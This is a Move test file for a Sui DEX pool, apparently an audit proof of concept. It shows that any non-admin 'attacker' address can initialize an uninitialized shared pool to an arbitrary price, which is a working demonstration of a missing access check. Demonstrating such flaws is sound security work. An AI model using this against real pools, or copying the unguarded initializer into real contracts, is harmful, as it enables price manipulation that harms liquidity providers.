#[test_only]
module mmt_v3::admin_escalation_test;

use mmt_v3::pool;
use mmt_v3::tick_math;
use mmt_v3::version;
use mmt_v3::test_helper::{Self as th, USDC, create_pool_};
use sui::clock;
use sui::sui::SUI;
use sui::test_scenario;

/// Initialization can be performed by any caller on an uninitialized shared pool.
/// This test demonstrates a non-admin address setting the initial sqrt price.
#[test]
public fun init_by_non_admin() {
    let deployer = @0xA1;
    let attacker = @0xB2;
    let mut scenario = test_scenario::begin(deployer);
    let version = th::take_version(test_scenario::ctx(&mut scenario));

    // Create and share pool WITHOUT initializing it
    create_pool_<SUI, USDC>(
        100,                // fee rate
        0,                  // (unused here)
        false,              // do not initialize
        &version,
        &mut scenario,
    );

    // Attacker initializes the shared pool to an arbitrary price
    test_scenario::next_tx(&mut scenario, attacker);
    let mut pool = th::take_pool<SUI, USDC>(&mut scenario);
    assert!(pool::sqrt_price(&pool) == 0);

    let clk = clock::create_for_testing(test_scenario::ctx(&mut scenario));
    let attack_price = tick_math::get_sqrt_price_at_tick(mmt_v3::i32::from(20));
    pool::initialize<SUI, USDC>(&mut pool, attack_price, &clk);
    assert!(pool::sqrt_price(&pool) == attack_price);

    clock::destroy_for_testing(clk);
    th::return_pool<SUI, USDC>(pool);
    version::destroy_version_for_testing(version);
    test_scenario::end(scenario);
}
